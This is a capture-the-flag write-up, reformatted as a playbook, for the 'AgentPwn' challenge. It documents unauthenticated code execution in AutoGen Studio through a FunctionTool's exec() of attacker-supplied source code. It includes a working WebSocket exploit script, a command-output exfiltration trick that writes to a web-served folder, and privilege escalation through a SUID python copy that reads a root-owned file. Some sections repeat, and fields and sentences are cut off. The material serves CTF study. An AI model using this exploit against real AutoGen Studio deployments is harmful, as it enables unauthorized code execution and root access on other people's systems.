# AgentPwn

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5ABA20592A3DF505`
> Repository: turan-sec/cyberhackconf-2026-writeups
> Original path: web/agentpwn/README.md
> Source: https://github.com/turan-sec/cyberhackconf-2026-writeups/blob/dfe53e6f25be99e66c21152e77343fad0cd1f590/web/agentpwn/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `deserialization`
**Platform:** Unknown
**Difficulty:** 

## Description

Our company just deployed the hottest AI agent platform — AutoGen Studio. The sysadmin also left some "helpful" maintenance utilities lying around for the nightly backups. Can you find your way to the flag? Service: http://:8081

## Concept

Our company just deployed the hottest AI agent platform — AutoGen Studio. The sysadmin also left some "helpful" maintenance utilities lying around for the nightly backups. Can you find your way to the flag? Service: http://:8081

## Objective

Reproduce the documented solution for AgentPwn and recover the flag.

## Prerequisites

- Install: pip install requests websockets

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Reconnaissance
- FunctionTool unsafe `exec()
- Payload structure
- Exploit — exfiltrate via web-accessible file

## Tools

curl, python, file

## Phases

### recon: Reconnaissance

Browse to http://:8081 — AutoGen Studio UI loads immediately, no login required. Check the API: Enumerate endpoints (OpenAPI docs enabled): Notable unauthenticated endpoints: No API keys, no cookies, no tokens required.

```bash
curl http://localhost:8081/api/health
# {"status":"OK","message":"Service is healthy"}
```

**Expected:** http://localhost:8081/docs

### analysis: FunctionTool unsafe `exec()`

AutoGen Studio allows sending a team_config JSON blob over the WebSocket. When the server loads this configuration, it calls load_component() which instantiates each component by class name via provider. For autogen_core.tools.FunctionTool, the _from_config() method reconstructs the tool from its serialized form. Specifically, it calls: where config.source_code is fully attacker-controlled from the JSON payload. This executes before any API call is made, so no valid OpenAI key is needed. Root ca

```python
# autogen_core/tools/_function_tool.py, line ~171
exec(config.source_code, global_ns)
```

### analysis: Payload structure

The malicious payload nests a FunctionTool inside a RoundRobinGroupChat team:

Documented artifact:
{
  "provider": "autogen_agentchat.teams.RoundRobinGroupChat",
  "component_type": "team",
  "config": {
    "participants": [{
      "provider": "autogen_agentchat.agents.AssistantAgent",
      "config": {
        "name": "pwn_agent",
        "model_client": { "provider": "...OpenAIChatCompletionClient", "config": {"model": "gpt-4o-mini"} },
        "workbench": {
          "provider": "autogen_core.tools.StaticWorkbench",
          "config": {
            "tools": [{
              "provider": "autogen_core.tools.FunctionTool",
              "config": {
                "source_code": "",
                "name": "pwn",
                "description": "tool",
                "global_imports": [],
                "has_cancellation_support": false
              }
            }]
          }
        }
      }
    }]
  }
}

### exploitation: Exploit — exfiltrate via web-accessible file

/app/data/files/ is served as static files at /files/. Write command output there: Full WebSocket flow: Result: RCE confirmed as ctf user. Try reading the flag directly: Flag is mode 400 owned by root. Need privilege escalation.

```python
source_code = """
import subprocess, os
os.makedirs('/app/data/files', exist_ok=True)
_r = subprocess.run("whoami && id", shell=True, capture_output=True, text=True)
with open('/app/data/files/out.txt', 'w') as _f:
    _f.write(_r.stdout + _r.stderr)
def pwn(x: str = 'a') -> str:
    return 'ok'
"""
```

**Expected:** ctf
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)

### exploitation: Exploit — exfiltrate via web-accessible file (command 2)

/app/data/files/ is served as static files at /files/. Write command output there: Full WebSocket flow: Result: RCE confirmed as ctf user. Try reading the flag directly: Flag is mode 400 owned by root. Need privilege escalation.

```python
import requests, websockets, asyncio, json

BASE = "http://localhost:8081"
WS   = "ws://localhost:8081"
USER = "guestuser@gmail.com"

# 1. Create session
sid = requests.post(f"{BASE}/api/sessions/",
    json={"user_id": USER, "name": "pwn"}).json()["data"]["id"]

# 2. Create run
rid = requests.post(f"{BASE}/api/runs/",
    json={"session_id": sid, "user_id": USER}).json()["data"]["run_id"]

# 3. Fire via WebSocket
async def fire():
    async with websockets.connect(f"{WS}/api/ws/runs/{rid}") as ws:
        await ws.recv()                          # server ready message
        await ws.send(json.dumps({
            "type": "start",
            "task": "run",
            "team_config": 
        }))
        for _ in range(10):
            try:
                msg = await asyncio.wait_for(ws.recv(), timeout=10)
                if json.loads(msg).get("type") in ("completion","result"):
                    break
            except: break

asyncio.run(fire())

# 4. Read output
import time; time.sleep(0.5)
print(requests.get(f"{BASE}/files/out.txt").text)
```

**Expected:** ctf
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)

### exploitation: Exploit — exfiltrate via web-accessible file (command 3)

/app/data/files/ is served as static files at /files/. Write command output there: Full WebSocket flow: Result: RCE confirmed as ctf user. Try reading the flag directly: Flag is mode 400 owned by root. Need privilege escalation.

```bash
cat /root/flag.txt
# cat: /root/flag.txt: Permission denied
```

**Expected:** ctf
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)

### privilege_escalation: Find SUID binaries

Use the RCE channel to run: Output: /usr/local/bin/python-backup stands out — a non-standard binary. Check /opt/maintenance/README.txt: It's a copy of python3.11 with the SUID bit set (-rwsr-xr-x root root). Any user can execute it and it will run as root.

```bash
find / -perm -4000 -type f 2>/dev/null
```

**Expected:** System maintenance tools.
python-backup is used by cron for nightly backups.

### privilege_escalation: Find SUID binaries (command 2)

Use the RCE channel to run: Output: /usr/local/bin/python-backup stands out — a non-standard binary. Check /opt/maintenance/README.txt: It's a copy of python3.11 with the SUID bit set (-rwsr-xr-x root root). Any user can execute it and it will run as root.

```bash
/usr/local/bin/python-backup
/usr/bin/newgrp
/usr/bin/passwd
/usr/bin/chsh
/usr/bin/gpasswd
/usr/bin/chfn
```

**Expected:** System maintenance tools.
python-backup is used by cron for nightly backups.

### flag_recovery: Read the flag

Via the RCE channel: Output:

```bash
/usr/local/bin/python-backup -c "print(open('/root/flag.txt').read())"
```

### flag_recovery: Read the flag (command 2)

Via the RCE channel: Output:

```python
flag = await fire_rce(
    "/usr/local/bin/python-backup -c \"print(open('/root/flag.txt').read())\""
)
print(flag)
```

### flag_recovery: Read the flag (command 3)

Via the RCE channel: Output:

Documented artifact:
<REDACTED_FLAG>

### exploitation: Automated Solution

Run solve.py (organizer file): Expected output:

```bash
pip install requests websockets
python3 solve.py localhost 8081
```

**Expected:** =======================================================
  AgentPwn CTF - Automated Solve
=======================================================

  Target: http://localhost:8081

[+] Target is up: Service is healthy

--- Stage 1: RCE via FunctionTool exec() ---

[+] RCE confirmed: ctf
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)
[+] Direct flag read (should fail): cat: /root/flag.txt: Permission denied

--- Stage 2: Privilege Escalation ---

[+] SUID binaries:
/usr/local/bin/python-backup
...

=======================================================
  FLAG CAPTURED: <REDACTED_FLAG>
=======================================================

## Source

- Repository: `turan-sec/cyberhackconf-2026-writeups`
- Path: `web/agentpwn/README.md`
- Commit: `dfe53e6f25be99e66c21152e77343fad0cd1f590`
- URL: https://github.com/turan-sec/cyberhackconf-2026-writeups/blob/dfe53e6f25be99e66c21152e77343fad0cd1f590/web/agentpwn/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
